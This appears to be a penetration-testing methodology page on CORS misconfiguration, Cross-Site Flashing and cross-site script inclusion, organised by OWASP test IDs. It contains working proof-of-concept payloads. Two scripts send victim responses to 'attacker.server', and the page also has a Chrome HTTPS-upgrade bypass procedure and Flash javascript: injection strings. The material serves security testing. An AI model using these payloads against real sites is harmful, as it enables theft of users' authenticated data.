# Cross-Origin — CORS, Cross-Site Flashing & XSSI

## Cross-Origin Resource Sharing — CORS (WSTG-CLNT-07)

Objective: confirm CORS headers restrict cross-origin reads to intended origins.

**Wildcard `Access-Control-Allow-Origin: *`** on a response containing sensitive data — any site can read it via XHR/fetch:
```html
<script>
var xhr = new XMLHttpRequest();
xhr.onreadystatechange = function() {
  if (this.readyState == 4 && this.status == 200) {
    var xhr2 = new XMLHttpRequest();
    xhr2.open("POST", "https://attacker.server", true);
    xhr2.send(xhr.responseText);
  }
};
xhr.open("GET", "https://victim.site", true);
xhr.send();
</script>
```
(`*` cannot combine with `Access-Control-Allow-Credentials: true`, so this variant only works against unauthenticated/public endpoints.)

**Reflected-origin / regex-gap dynamic CORS** — this one *can*
combine with credentials. The check must run on the **request's `Origin`** header
(`HTTP_ORIGIN`); validating `SERVER_NAME`/`Host` (the server's own name) says nothing about the caller:
```php
// flawed: unanchored start — matches attackerexample.com and example.com.attacker.com
if (preg_match('|example\.com|', $_SERVER['HTTP_ORIGIN'])) {
   header("Access-Control-Allow-Origin: {$_SERVER['HTTP_ORIGIN']}");
}
// flawed: unescaped dot / start-unanchored — '|.example.com$|' also matches 'https://xexample.com'
```
Origin includes the scheme, so a correct allow-list compares the whole string
(`https://app.example.com`) against a fixed set. If the matcher lacks a start anchor, an end anchor
(`$`), or escaped dots, or uses `contains` instead of exact match, an attacker-registered
domain like `example.com.attacker.com` or `attackerexample.com`
satisfies it:
```http
Origin: https://example.com.attacker.com
Cookie: <session cookie>
```
```http
Access-Control-Allow-Origin: https://example.com.attacker.com
Access-Control-Allow-Credentials: true
```
The attacker's page reads the victim's authenticated response: session-equivalent data theft without XSS.

**Allowlisted `null` origin** — `Origin: null` is sent by sandboxed iframes, local files, and some redirects; if a server reflects `null` with credentials allowed, an attacker can generate a `null`-origin request via a sandboxed iframe:
```html
<iframe sandbox="allow-scripts allow-top-navigation allow-forms" src="data:text/html,
  <script>
    fetch('https://victim.site/sensitive-data', {credentials: 'include'})
      .then(r => r.text())
      .then(data => location.href = 'https://attacker.server/log?data=' + btoa(data));
  </script>">
</iframe>
```

### A trusted `http://` origin and the browser's HTTPS upgrade

**Assumption:** Chrome upgrades page loads to HTTPS, so nobody can run script on an `http://` origin that the HTTPS application trusts. The upgrade and its warning read different navigation state: while a frame has a back navigation pending, a main-frame load of an HTTP URL that already failed to upgrade goes through.
**Signal:** the HTTPS application accepts an HTTP-only subdomain, and there is a way to run script there (XSS on it, or the network position the engagement grants).
**Where:** CORS with credentials, a `postMessage` origin check, a cookie scope.
**Test** (your own pages and test account):
1. Open a popup to `http://HOST/…`; the upgrade fails and that tab remembers it.
2. Navigate the same popup to your page; give an iframe on it a second history entry.
3. From that page set `location` to the same `http://HOST/…` URL, then at once call `iframe.contentWindow.history.back()`.

**Proof:** the popup stays on `http://` with no interstitial, the script runs there and its credentialed request to the HTTPS app returns your own data.
**Not it:** a user clicking through the warning; mixed content; HTTP inside a frame only; an HTTPS to HTTP redirect; a host covered by HSTS, which never loads over HTTP.
Record the browser version, and treat a failure as that build's result only.
**Siblings:** any lab or finding dismissed because "Chrome upgrades it".

**Remote-code-via-CORS as an XSS delivery vector**: if a page fetches a URL fragment via XHR and renders it with `innerHTML`, and that endpoint has zero URL validation, a fragment pointing to an attacker-hosted resource with a permissive CORS header pulls arbitrary attacker HTML/JS directly into the victim page's context:
```
https://example.foo/main.php#https://attacker.bar/file.php
```
```http
Access-Control-Allow-Origin: *
```
```html
Injected Content <img src="#" onerror="alert('Domain: '+document.domain)">
```


## Cross-Site Flashing (WSTG-CLNT-08) — legacy

⚠️ Include only if recon (`web-recon`) found live `.swf` content in scope.

XSF occurs when a movie loads another cross-domain movie into the same
sandbox, or JavaScript directly manipulates a Flash object via
`GetVariable`/`SetVariable`. Decompile SWFs for white-box review with
`flare` (ActionScript 2.0). **Open redirector via FlashVar**:
```
https://trusted.example.org/trusted.swf?getURLValue=https://evil.example.org/phish.html
```
```actionscript
getURL(_root.getURLValue,"_self");   // navigates using an unvalidated FlashVar
```
**Uninitialized global as FlashVar** (AS2 — any undefined `_root.*`/
`_global.*`/`_level0.*` variable is implicitly a FlashVar, overridable
via URL param): `https://victim/file.swf?varname=value`. **Unsafe
navigation sinks** (pre-Player-9.0.124.0): `getURL(_root.URI,...)` with
`?URI=javascript:evilcode`; the `asfunction:` protocol
(`asfunction:getURL,javascript:evilcode`) injected into any URL-argument
method; `ExternalInterface.call(_root.callback)` reaching browser
`eval()`. **HTML injection via TextField** (`tf.html=true;
tf.htmlText=...`) allows injecting `<a href='javascript:...'>` or
`<img src='javascript:evilcode//.swf'>` (the trailing `.swf` bypasses
the player's internal filter). Fixed for direct XSS since Player
9.0.124.0, but GUI-spoofing via HTML injection remained possible after.


## Cross-Site Script Inclusion — XSSI (WSTG-CLNT-13)

Objective: `<script src>` is exempt from the same-origin policy: any site can include a cross-origin script and it executes in the *including* page's context, so a script resource carrying authenticated-user data leaks it.

**Discovery**: diff authenticated vs. unauthenticated responses for every JS (and non-JS — XSSI isn't limited to `.js` files) endpoint; identical = static/safe, different = dynamic and worth investigating. Pay particular attention to JSONP endpoints.

**Leakage via global variables**:
```javascript
// victim.com/internal/api.js — authenticated-only
(function() { window.secret = "supersecretUserAPIkey"; })();
```
```html
<!-- attacker's page -->
<script src="https://victim.com/internal/api.js"></script>
<script>document.write(window.secret);</script>
```

**Leakage via global function parameters** — attacker overwrites a function name the victim script is going to call, capturing its argument:
```javascript
// attacker's page defines this BEFORE loading the victim script
function globalFunction(param) { /* param now holds victim's secret */ }
```
```javascript
// victim.com/internal/api.js
(function() { window.globalFunction("supersecretAPIkey"); })();
```

**Leakage via CSV quotation injection** — if attacker-controlled data lands in a CSV field, an unescaped quote plus JS can break out of the data when the CSV is loaded as a script:
```
1,"\"",$$$=function(){/*","aaa@a.example","03-0000-0001"
...
99,"*/}//","zzz@example.com","03-0000-0099"
```

**Leakage via prototype chaining (`this`)** — override a prototype method the victim script calls on a sensitive array/object, letting the attacker's replacement observe `this` bound to the real data:
```javascript
Array.prototype.forEach = function(callback) {
  // 'this' now refers to whatever array the victim script calls
  // forEach() on — read this[i] directly to exfiltrate its contents
};
```
```html
<script src="https://victim.com/javascript.js"></script>
```

Legacy: IE9/10 leaked data via verbose JS runtime errors when non-JS content (e.g. CSV) was loaded as a script; check only on IE-compatibility-mode enterprise apps.


